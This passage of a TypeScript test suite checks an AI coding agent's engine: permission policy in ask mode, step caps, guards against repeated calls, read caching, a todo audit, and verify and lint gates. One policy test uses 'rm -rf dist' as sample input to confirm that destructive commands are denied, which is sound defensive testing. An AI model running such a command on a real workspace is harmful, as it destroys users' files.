    ok('F. a pinned tool maps to the function shape',
      JSON.stringify(toRouterToolChoice({ type: 'tool', toolName: 'exitPlanMode' }))
        === '{"type":"function","function":{"name":"exitPlanMode"}}',
      JSON.stringify(toRouterToolChoice({ type: 'tool', toolName: 'exitPlanMode' })));
    ok('F. auto/none pass through, unset stays unset',
      toRouterToolChoice({ type: 'auto' }) === 'auto' && toRouterToolChoice({ type: 'none' }) === 'none'
      && toRouterToolChoice(undefined) === undefined);

    const askTools = buildV3ToolSet('ask');
    ok('F. web tools offered in ask mode too', 'webSearch' in askTools && 'fetchUrl' in askTools);

    // Ask mode = read-only Q&A: file mutators are withheld by the toolset AND hard-denied
    // by the policy. Shell is offered READ-ONLY — `git log` auto-runs, destructive commands
    // are denied outright, the ambiguous rest go through the approval channel.
    ok('F. runCommand offered read-only in ask mode', 'runCommand' in askTools);
    ok('F. ask mode still has no editors',
      !('editFile' in askTools) && !('writeFile' in askTools) && !('deleteFile' in askTools));
    const askPolicy = { ...prodDefaultPolicy, sessionMode: 'ask' as const, mode: 'full-auto' as const, alwaysAllow: new Set(['editFile']), alwaysDeny: new Set<string>() };
    const askEdit = await resolvePolicy({ toolName: 'editFile' }, askPolicy);
    ok('F. edits hard-denied in ask mode even under full-auto + alwaysAllow',
      (askEdit as { type: string }).type === 'denied', JSON.stringify(askEdit));
    const askReadOnly = await resolvePolicy({ toolName: 'runCommand', input: { command: 'git log --oneline -5' } }, askPolicy);
    ok('F. read-only shell auto-runs in ask mode',
      (askReadOnly as { type: string }).type === 'approved', JSON.stringify(askReadOnly));
    const askDanger = await resolvePolicy({ toolName: 'runCommand', input: { command: 'rm -rf dist' } }, askPolicy);
    ok('F. destructive shell hard-denied in ask mode even under full-auto',
      (askDanger as { type: string }).type === 'denied', JSON.stringify(askDanger));
    let asked = 0;
    const askAmbiguous = await resolvePolicy(
      { toolName: 'runCommand', input: { command: 'npm test' } },
      { ...askPolicy, mode: 'ask' as const },
      async () => { asked++; return 'allow'; },
    );
    ok('F. ambiguous shell asks in ask mode (no blanket allow)',
      (askAmbiguous as { type: string }).type === 'approved' && asked === 1, JSON.stringify(askAmbiguous));
  }

  // ── Scenario 26: a turn cut by the STEP CAP must say so ─────────────────────
  // Before 2026-09-05 the cap ended the turn with paused: undefined, indistinguishable from a
  // finished one — no Continue button, no explanation. docs/AGENT_RELIABILITY_PLAN_2026-09-05.md §0.1.
  {
    const ws = makeWorkspace();
    // Distinct SUCCEEDING calls, so this exercises the cap and not the no-progress guard.
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'bar.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'bar.txt' } }] },
      { text: 'never reached — the cap stops the turn first' },
    ], 's26');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'keep reading' }],
      mode: 'agent',
      maxStepsPerTurn: 4,
    })));
    ok('26. the cap actually bound the turn', model.calls.length === 4, `calls=${model.calls.length}`);
    ok('26. a capped turn is RESUMABLE, not a silent success', out.paused === true, `paused=${out.paused}`);
    ok('26. and it names the reason', out.stopReason === 'budget', `stopReason=${out.stopReason}`);
    ok('26. the work done so far is preserved for the resume',
      (out.workMessages?.length ?? 0) > 0, `workMessages=${out.workMessages?.length}`);
  }

  // ── Scenario 26b: maxStepsPerTurn is a real setting, not decoration ──────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'bar.txt' } }] },
      { text: 'done within the budget' },
    ], 's26b');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'read both' }],
      mode: 'agent',
      maxStepsPerTurn: 10,
    })));
    ok('26b. a turn that finishes inside the cap is NOT marked paused',
      out.paused !== true && out.stopReason === undefined, `paused=${out.paused} stopReason=${out.stopReason}`);
    ok('26b. and finishes normally', out.finishReason === 'stop', `finish=${out.finishReason}`);
  }

  // ── Scenario 27: a model repeating one FAILING call stops instead of thrashing ─
  // v3 tools never throw — they return `{ error }` — so a failing edit looked like an ordinary
  // result to everything. A model could re-issue the identical call until the step cap, burning
  // 50 free-tier requests for zero work. §0.2.
  {
    const ws = makeWorkspace();
    const bad = { path: 'foo.txt', search: 'this text is not in the file', replace: 'x' };
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { text: 'The search text is not in foo.txt; nothing was changed.' },
    ], 's27');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt' }],
      mode: 'agent',
      autoApprove: true,
      maxStepsPerTurn: 50,
    })));
    ok('27. stopped at the third identical failure, not at the step cap — then ONE tool-less wrap-up',
      model.calls.length === 4 && (model.calls[3].toolChoice as { type?: string } | undefined)?.type === 'none',
      `calls=${model.calls.length} toolChoice=${JSON.stringify(model.calls[3]?.toolChoice)}`);
    ok('27. so the stuck turn tells the user what happened instead of nothing',
      out.text.includes('nothing was changed'), JSON.stringify(out.text));
    ok('27. the turn is resumable rather than silently over', out.paused === true, `paused=${out.paused}`);
    ok('27. and reports WHY it stopped', out.stopReason === 'stuck', `stopReason=${out.stopReason}`);
    ok('27. the file was never touched', ws.read('foo.txt') === 'hello world', ws.read('foo.txt'));
  }

  // ── Scenario 27b: a SUCCESS clears the streak — retrying is not thrashing ────
  {
    const ws = makeWorkspace();
    const bad = { path: 'foo.txt', search: 'absent text', replace: 'x' };
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'fixed' } }] },
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { toolCalls: [{ toolName: 'editFile', input: bad }] },
      { text: 'recovered, then explored again' },
    ], 's27b');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt' }],
      mode: 'agent',
      autoApprove: true,
      maxStepsPerTurn: 50,
    })));
    ok('27b. two failures then progress does NOT trip the guard',
      model.calls.length === 6 && out.stopReason === undefined,
      `calls=${model.calls.length} stopReason=${out.stopReason}`);
    ok('27b. the successful edit applied', ws.read('foo.txt') === 'fixed world', ws.read('foo.txt'));
  }

  // ── Scenario 27c: an identical READ repeated is served from cache, then stops the turn ──
  // Live repro 2026-09-06: grep "distance" 15× and the same readFile 8× in one turn, three
  // minutes, no answer. The second copy gets the earlier result back with a note; the fourth
  // pauses the turn as stuck. A different read in between is real work and is not counted.
  {
    const ws = makeWorkspace();
    const same = { path: 'foo.txt' };
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: same }] },
      { toolCalls: [{ toolName: 'readFile', input: same }] },
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt', offset: 1, limit: 1 } }] },
      { toolCalls: [{ toolName: 'readFile', input: same }] },
      { toolCalls: [{ toolName: 'readFile', input: same }] },
      { text: 'foo.txt says hello world.' },
    ], 's27c');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'what is in foo.txt' }],
      mode: 'agent',
      autoApprove: true,
      maxStepsPerTurn: 50,
    })));
    const results = out.workMessages?.filter((m) => m.role === 'tool').map((m) => String(m.content)) ?? [];
    ok('27c. the second identical read is answered from cache with a note',
      results[1]?.includes('Identical readFile call #2') && results[1]?.includes('hello world'), results[1]?.slice(0, 80));
    // Every copy carries the content, not just the second: ageToolOutputs elides an older tool
    // result and tells the model to re-run to see it again, so a cached answer that withheld the
    // content left it blind to a file it had already read (2026-09-16).
    ok('27c. later copies still carry the content',
      !!results[3] && results[3].includes('#3') && results[3].includes('hello world'), results[3]?.slice(0, 80));
    ok('27c. the fourth identical read pauses the turn as stuck, after ONE tool-less wrap-up',
      out.stopReason === 'stuck' && out.paused === true && model.calls.length === 6
        && (model.calls[5].toolChoice as { type?: string } | undefined)?.type === 'none',
      `calls=${model.calls.length} stopReason=${out.stopReason}`);
  }

  // ── Scenario 27f: an identical DENIED call repeated stops the turn — QA 2026-12-24 ────────────
  // Denied calls are `tool-approval-response` parts, never `toolResults`, so noteStep never saw
  // them: a model re-issuing the same forbidden call kept asking for approval until the step cap
  // (probe: 5 denials → 6 model calls, 5 approval prompts, no stop, no stuck pause).
  {
    const ws = makeWorkspace();
    const denied = { path: 'foo.txt', search: 'hello', replace: 'nope' };
    const model = createMockModel([
      { toolCalls: [{ toolName: 'editFile', input: denied }] },
      { toolCalls: [{ toolName: 'editFile', input: denied }] },
      { toolCalls: [{ toolName: 'editFile', input: denied }] },
      { text: 'I could not edit foo.txt — the change was not approved.' },
    ], 's27f');
    const tr = engineTracker();
    const out = await withCommandApproval('always', () => runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'edit foo.txt' }],
      mode: 'agent',
      sessionId: 's27f',
      maxStepsPerTurn: 50,
      ...tr.wire('reject'),
    }))));
    ok('27f. three identical denials stop the turn, then ONE tool-less wrap-up',
      model.calls.length === 4 && (model.calls[3].toolChoice as { type?: string } | undefined)?.type === 'none',
      `calls=${model.calls.length} toolChoice=${JSON.stringify(model.calls[3]?.toolChoice)}`);
    ok('27f. the denial loop is a resumable stuck pause, not a silent run to the step cap',
      out.paused === true && out.stopReason === 'stuck', `paused=${out.paused} stopReason=${out.stopReason}`);
    ok('27f. the user was asked exactly 3 times, not up to the step cap',
      tr.asks.length === 3, `asks=${tr.asks.length}`);
    ok('27f. the file was never touched', ws.read('foo.txt') === 'hello world', ws.read('foo.txt'));
  }

  // ── Scenario 27g: a control tool (todoWrite) repeated is NOT a repeat-read loop — QA 2026-12-24 ─
  // todoWrite is in READ_ONLY_TOOLS (the policy auto-approves it), so the read wrapper cached it
  // and counted it as a repeat read: writing the same task list four times marked the turn stuck
  // and the host never saw the later writes. Control tools now pass through uncached, uncounted.
  {
    const ws = makeWorkspace();
    const todos = [
      { content: 'Inspect the config', status: 'pending' as const },
      { content: 'Fix the redirect', status: 'in_progress' as const },
    ];
    const model = createMockModel([
      { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
      { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
      { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
      { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
      { text: 'listed the plan' },
    ], 's27g');
    const seenTodos: number[] = [];
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'plan the work' }],
      mode: 'agent',
      autoApprove: true,
      maxStepsPerTurn: 50,
      onTodos: (t) => { seenTodos.push(t.length); },
    })));
    ok('27g. four identical todoWrite calls do NOT trip the repeat-read guard',
      model.calls.length === 5 && out.stopReason === undefined,
      `calls=${model.calls.length} stopReason=${out.stopReason}`);
    ok('27g. every todoWrite reached the host (never served from a cache)',
      seenTodos.length === 4, `onTodos=${seenTodos.length}`);
    const lastMsg = JSON.stringify(model.calls.at(-1)?.messages ?? '');
    ok('27g. no cached "Identical todoWrite" note was ever injected', !lastMsg.includes('Identical todoWrite'));
  }

  // ── Scenario 27e: an EDIT invalidates the read cache ────────────────────────
  // Live repro 2026-09-16: a blade file was read, edited, re-read — and the re-read returned the
  // PRE-EDIT content with "the result is unchanged", so the model redid the same fix for 24
  // minutes. A read after a write is not a repeat; only reads with nothing in between are.
  {
    const ws = makeWorkspace();
    const same = { path: 'foo.txt' };
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: same }] },
      { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'goodbye' } }] },
      { toolCalls: [{ toolName: 'readFile', input: same }] },
      { text: 'done' },
    ], 's27e');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'fix foo.txt' }],
      mode: 'agent',
      autoApprove: true,
      maxStepsPerTurn: 50,
    })));
    const results = out.workMessages?.filter((m) => m.role === 'tool').map((m) => String(m.content)) ?? [];
    const reread = results[results.length - 1] ?? '';
    ok('27e. the re-read after an edit is NOT served from the cache', !reread.includes('Identical'), reread.slice(0, 80));
    ok('27e. and it shows the edited content', reread.includes('goodbye'), reread.slice(0, 80));
    ok('27e. the turn is not marked stuck', out.stopReason === undefined, String(out.stopReason));
  }

  // ── Scenario 15b: a CONTINUE inherits the task list ─────────────────────────
  // Repro 2026-09-07: a todo-driven turn hit the 50-step cap; Continue started a fresh turn
  // whose transcript no longer carried the todoWrite result, so the list was gone from both
  // the model's context and the UI.
  {
    const ws = makeWorkspace();
    const carried = [
      { content: 'Add the validation', status: 'completed' as const },
      { content: 'Update the call sites', status: 'in_progress' as const },
      { content: 'Add a regression test', status: 'pending' as const },
    ];
    const m = createMockModel([{ text: 'picking up where I stopped' }], 's15b');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
      messages: [{ role: 'user', content: 'Continue from where you left off.' }],
      mode: 'agent',
      todos: carried,
    })));
    const sys = String((m.calls[0]?.messages ?? []).find((x: { role?: string }) => x.role === 'system')?.content ?? '');
    ok('15b. the carried list reaches the resumed turn', sys.includes('<task_list>'), sys.slice(-120));
    ok('15b. unfinished items are named', sys.includes('Update the call sites') && sys.includes('Add a regression test'));
    ok('15b. finished ones are marked done, not dropped', sys.includes('[x] Add the validation'));
    ok('15b. and it says not to restart them', sys.includes('Do not restart finished items'));

    // An all-done list must never leak into unrelated later work.
    const m2 = createMockModel([{ text: 'new task' }], 's15b-done');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m2, engineOpts({
      messages: [{ role: 'user', content: 'something else entirely' }],
      mode: 'agent',
      todos: [{ content: 'Add the validation', status: 'completed' as const }],
    })));
    const sys2 = String((m2.calls[0]?.messages ?? []).find((x: { role?: string }) => x.role === 'system')?.content ?? '');
    ok('15b. a fully completed list is not injected', !sys2.includes('<task_list>'));

    const m3 = createMockModel([{ text: 'plain' }], 's15b-none');
    await runWithWorkspaceRoot(ws.root, () => engineTurn(m3, engineOpts({
      messages: [{ role: 'user', content: 'hello' }], mode: 'agent',
    })));
    const sys3 = String((m3.calls[0]?.messages ?? []).find((x: { role?: string }) => x.role === 'system')?.content ?? '');
    ok('15b. no list, no block', !sys3.includes('<task_list>'));
  }

  // ── Scenario 27d: the TODO AUDIT — a declared "done" is checked, not believed ──
  // Pochi's completion audit, in the verify gate's bounded shape: agent mode, only when the
  // turn used todoWrite, one read-only sub-agent, at most one fix pass.
  {
    const { __setSubagentModelForTests } = await import('../src/agent/core/subagent');
    // 3 items: the audit gate (2026-11-11) runs only on multi-todo turns — one declared-done
    // item is trivia, three is a plan worth checking.
    const todos = [
      { content: 'Locate the distance rule', status: 'completed' },
      { content: 'Add min:0 validation to distance', status: 'completed' },
      { content: 'Report the change', status: 'pending' },
    ];

    // (a) the auditor finds no evidence → the turn gets one more pass, then ships
    {
      const ws = makeWorkspace();
      const auditor = createMockModel([{ text: 'INCOMPLETE: no min:0 validation exists in the request rules.' }], 's27d-audit');
      __setSubagentModelForTests(auditor as never);
      const m = createMockModel([
        { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { text: 'finished' },
        { text: 'you are right — added it now' },
      ], 's27d-a');
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'add the validation' }],
        mode: 'agent', autoApprove: true,
      })));
      __setSubagentModelForTests(undefined);
      ok('27d. the auditor was asked about the completed todo',
        JSON.stringify(auditor.calls[0]?.messages ?? []).includes('min:0 validation'), 'auditor saw no todo');
      ok('27d. a missing-evidence verdict is reported', out.auditOutcome === 'incomplete', String(out.auditOutcome));
      ok('27d. and the turn got ONE more pass with the verdict',
        JSON.stringify(m.calls[m.calls.length - 1]?.messages ?? []).includes('could not find evidence'), `calls=${m.calls.length}`);
      ok('27d. the turn still ships its work', out.text.length > 0 && ws.read('foo.txt') === 'done world', ws.read('foo.txt'));
    }

    // (b) evidence found → nothing extra happens
    {
      const ws = makeWorkspace();
      const auditor = createMockModel([{ text: 'VERIFIED\nfoo.txt:1 holds the change.' }], 's27d-ok');
      __setSubagentModelForTests(auditor as never);
      const m = createMockModel([
        { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { text: 'finished' },
      ], 's27d-b');
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'add the validation' }],
        mode: 'agent', autoApprove: true,
      })));
      __setSubagentModelForTests(undefined);
      ok('27d. a verified audit adds no pass', out.auditOutcome === 'verified' && m.calls.length === 3, `${out.auditOutcome} calls=${m.calls.length}`);
    }

    // (d) a DEAD auditor is not a clean verdict (audit 2026-12-22). runSubagent returns
    // stepsCount 0 + "Sub-agent investigation stopped early: …" when its provider call fails;
    // reading that as 'verified' told the user independent verification happened when nothing did.
    {
      const ws = makeWorkspace();
      const deadAuditor = createMockModel([{ error: new Error('provider down') }], 's27d-dead');
      __setSubagentModelForTests(deadAuditor as never);
      const m = createMockModel([
        { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { text: 'finished' },
      ], 's27d-d');
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'add the validation' }],
        mode: 'agent', autoApprove: true,
      })));
      __setSubagentModelForTests(undefined);
      ok('27d. a dead auditor is NOT reported as verified', out.auditOutcome === undefined, String(out.auditOutcome));
      ok('27d. and the turn still ships its work', out.text.length > 0 && ws.read('foo.txt') === 'done world', ws.read('foo.txt'));
    }

    // (c) no todos, or the gate off → the auditor is never called
    {
      const ws = makeWorkspace();
      const auditor = createMockModel([{ text: 'VERIFIED' }], 's27d-none');
      __setSubagentModelForTests(auditor as never);
      const m = createMockModel([{ text: 'just answering' }], 's27d-c');
      const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(m, engineOpts({
        messages: [{ role: 'user', content: 'what is 2+2' }], mode: 'agent',
      })));
      ok('27d. a turn with no todos never runs the audit', auditor.calls.length === 0 && out.auditOutcome === undefined);

      const m2 = createMockModel([
        { toolCalls: [{ toolName: 'todoWrite', input: { todos } }] },
        { text: 'finished' },
      ], 's27d-off');
      const out2 = await runWithWorkspaceRoot(ws.root, () => engineTurn(m2, engineOpts({
        messages: [{ role: 'user', content: 'do it' }], mode: 'agent', auditTodos: false,
      })));
      __setSubagentModelForTests(undefined);
      ok('27d. auditTodos:false disables it', auditor.calls.length === 0 && out2.auditOutcome === undefined);
    }
  }

  // ── Scenario 28: the VERIFY GATE and the WORK REPORT (§2.1 / §2.2) ───────────
  // Both shipped fully built and never invoked for the whole v3 era: verifyCommand.ts had zero
  // callers while two settings advertised it, and WorkReportData was declared, posted, rendered
  // live and on replay — and never once produced by the engine.
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    // A command the temp workspace really runs, so the gate is exercised end to end.
    g.__tiermuxTestConfig = { ...(prev ?? {}), verifyCommand: 'exit 0' };
    let out: AgentResult;
    try {
      const model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'verified' } }] },
        { text: 'edited' },
      ], 's28');
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
        verifyFixRounds: 2,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28. the verify gate ran and passed', out.verifyOutcome === 'passed', `verifyOutcome=${out.verifyOutcome}`);
    ok('28. a work report is produced at all (it never was before)', !!out.workReport, 'AgentResult.workReport');
    const r = out.workReport!;
    ok('28. the report is the versioned shape the webview renders', r.version === 1);
    ok('28. it names the verify outcome in USER vocabulary', r.verifyOutcome === 'verified', String(r.verifyOutcome));
    ok('28. it carries the command that was run', r.verifyCmd === 'exit 0', String(r.verifyCmd));
    ok('28. no fix rounds were needed', r.fixRounds === 0, String(r.fixRounds));
    ok('28. changed files use the A/M/D badge vocabulary',
      r.changedFiles.length === 1 && r.changedFiles[0].path.endsWith('foo.txt') && r.changedFiles[0].status === 'M',
      JSON.stringify(r.changedFiles));
    ok('28. the tool tally counts the edit', r.toolTally.some((t) => t.name === 'editFile' && t.count === 1),
      JSON.stringify(r.toolTally));
    ok('28. telemetry describes the turn', r.telemetry.toolCalls === 1 && r.telemetry.elapsedMs >= 0,
      JSON.stringify(r.telemetry));
  }

  // ── Scenario 28b: a FAILING verify command drives BOUNDED fix rounds ─────────
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    g.__tiermuxTestConfig = { ...(prev ?? {}), verifyCommand: 'exit 1' };
    let out: AgentResult;
    let model!: ReturnType<typeof createMockModel>;
    try {
      model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'broken' } }] },
        { text: 'edited' },
        // Two fix rounds, one model call each. The command keeps failing, so the gate gives up.
        { text: 'attempted fix 1' },
        { text: 'attempted fix 2' },
      ], 's28b');
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
        verifyFixRounds: 2,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28b. a persistent failure is reported as failed', out.verifyOutcome === 'failed', `verifyOutcome=${out.verifyOutcome}`);
    ok('28b. the fix rounds are BOUNDED by the setting', out.workReport?.fixRounds === 2, String(out.workReport?.fixRounds));
    ok('28b. the agent owned the recheck (2 + 2 fix rounds = 4 model calls)',
      model.calls.length === 4, `calls=${model.calls.length}`);
    ok('28b. the edit still stands — a failed verify never reverts work',
      ws.read('foo.txt') === 'broken world', ws.read('foo.txt'));
    // A fix round's reply used to REPLACE the turn's summary, so a failed gate shipped the fix
    // note alone and the user lost the account of what was done.
    ok('28b. the turn summary survives the fix rounds', out.text.startsWith('edited'), JSON.stringify(out.text));
    ok('28b. and every fix note is kept with it',
      out.text.includes('attempted fix 1') && out.text.includes('attempted fix 2'), JSON.stringify(out.text));
  }

  // ── Scenario 28d: a fix round that dies on the wire keeps its edits in the transcript ──
  // onEnd never fires for an errored stream; pass 1 folded its finished steps back in, the
  // continuation passes did not — the fix round's edit was on disk but missing from the
  // transcript and the changed-files list (review 2026-11-12).
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    g.__tiermuxTestConfig = { ...(prev ?? {}), verifyCommand: 'exit 1' };
    let out: AgentResult;
    try {
      const model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'broken' } }] },
        { text: 'edited' },
        { toolCalls: [{ toolName: 'editFile', input: { path: 'bar.txt', search: 'second', replace: 'fixed' } }] },
        { error: new Error('TierMux: all candidates failed: 503') },
      ], 's28d');
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
        verifyFixRounds: 1,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28d. the fix round\'s edit landed on disk', ws.read('bar.txt') === 'fixed file', ws.read('bar.txt'));
    ok('28d. …and is in the changed-files list', (out.changedFiles ?? []).some((f) => f.path === 'bar.txt'), JSON.stringify(out.changedFiles));
    ok('28d. …and in the transcript the next turn reads',
      JSON.stringify(out.workMessages ?? []).includes('bar.txt'), `${(out.workMessages ?? []).length} work message(s)`);
  }

  // ── Scenario 28c: no mutation ⇒ no gate, no card ─────────────────────────────
  {
    const ws = makeWorkspace();
    const model = createMockModel([
      { toolCalls: [{ toolName: 'readFile', input: { path: 'foo.txt' } }] },
      { text: 'it says hello world' },
    ], 's28c');
    const out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
      messages: [{ role: 'user', content: 'what does foo.txt say?' }],
      mode: 'agent',
    })));
    ok('28c. a read-only turn runs no verify command', out.verifyOutcome === undefined, String(out.verifyOutcome));
    ok('28c. and produces no work report (an empty card is worse than none)',
      out.workReport === undefined, JSON.stringify(out.workReport));
  }

  // ── Scenario 28e: the LINT GATE — per-edit linter, bounded fix rounds ────────
  // Same mechanical family as the verify gate (invariant 8): the linter's exit code on the
  // files the turn touched is the trigger; 'off' disables; no linter ⇒ silence.
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    g.__tiermuxTestConfig = { ...(prev ?? {}), lintCommand: 'node -e "process.exit(0)"' };
    let out: AgentResult;
    try {
      const model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'linted' } }] },
        { text: 'edited' },
      ], 's28e');
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28e. a clean lint pass is reported', out.lintOutcome === 'passed', `lintOutcome=${out.lintOutcome}`);
    ok('28e. the report carries the lint record', out.workReport?.lintOutcome === 'passed' && out.workReport?.lintCmd?.includes('process.exit(0)'),
      JSON.stringify({ o: out.workReport?.lintOutcome, c: out.workReport?.lintCmd }));
  }

  // ── Scenario 28f: a FAILING lint command drives BOUNDED fix rounds ──────────
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    g.__tiermuxTestConfig = { ...(prev ?? {}), lintCommand: 'node -e "process.exit(1)"' };
    let out: AgentResult;
    let model!: ReturnType<typeof createMockModel>;
    try {
      model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'lintfail' } }] },
        { text: 'edited' },
        { text: 'attempted lint fix 1' },
        { text: 'attempted lint fix 2' },
      ], 's28f');
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
        lintFixRounds: 2,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28f. persistent lint findings are reported as failed', out.lintOutcome === 'failed', `lintOutcome=${out.lintOutcome}`);
    ok('28f. the fix rounds are BOUNDED by the setting', out.workReport?.lintRounds === 2, String(out.workReport?.lintRounds));
    ok('28f. the agent owned the recheck (2 + 2 lint rounds = 4 model calls)',
      model.calls.length === 4, `calls=${model.calls.length}`);
    ok('28f. the turn summary survives the lint rounds', out.text.startsWith('edited'), JSON.stringify(out.text));
  }

  // ── Scenario 28g: lintCommand 'off' and no-lintable-files both stay silent ──
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    g.__tiermuxTestConfig = { ...(prev ?? {}), lintCommand: 'off' };
    let out: AgentResult;
    try {
      const model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'off' } }] },
        { text: 'edited' },
      ], 's28g');
      out = await runWithWorkspaceRoot(ws.root, () => engineTurn(model, engineOpts({
        messages: [{ role: 'user', content: 'edit foo.txt' }],
        mode: 'agent',
        autoApprove: true,
      })));
    } finally {
      g.__tiermuxTestConfig = prev;
    }
    ok('28g. lintCommand "off" disables the gate', out.lintOutcome === undefined, String(out.lintOutcome));
  }

  // ── Scenario 28h: the verify verdict describes the FINAL tree ───────────────
  // The verify gate runs FIRST; the audit / review / lint fix passes edit files AFTER it, so a
  // fix pass could break the build while the report still said "✅ Verified" (audit 2026-12-22).
  // Any fix pass that appends a mutating tool call arms ONE re-run of the same command.
  {
    const ws = makeWorkspace();
    const g = globalThis as { __tiermuxTestConfig?: Record<string, unknown> };
    const prev = g.__tiermuxTestConfig;
    const foo = path.join(ws.root, 'foo.txt');
    // Passes until the file says 'broken' — so a LATER fix pass breaking it must be seen.
    const guard = `node -e "process.exit(String(require('fs').readFileSync('${foo}','utf8')).includes('broken')?1:0)"`;
    g.__tiermuxTestConfig = { ...(prev ?? {}), verifyCommand: guard, lintCommand: 'node -e "process.exit(1)"' };
    let out: AgentResult;
    try {
      const model = createMockModel([
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'hello', replace: 'done' } }] },
        { text: 'edited' },
        // The lint-fix pass BREAKS the file the verify gate had already passed.
        { toolCalls: [{ toolName: 'editFile', input: { path: 'foo.txt', search: 'done', replace: 'broken' } }] },
        { text: 'lint fixed' },
      ], 's28h');
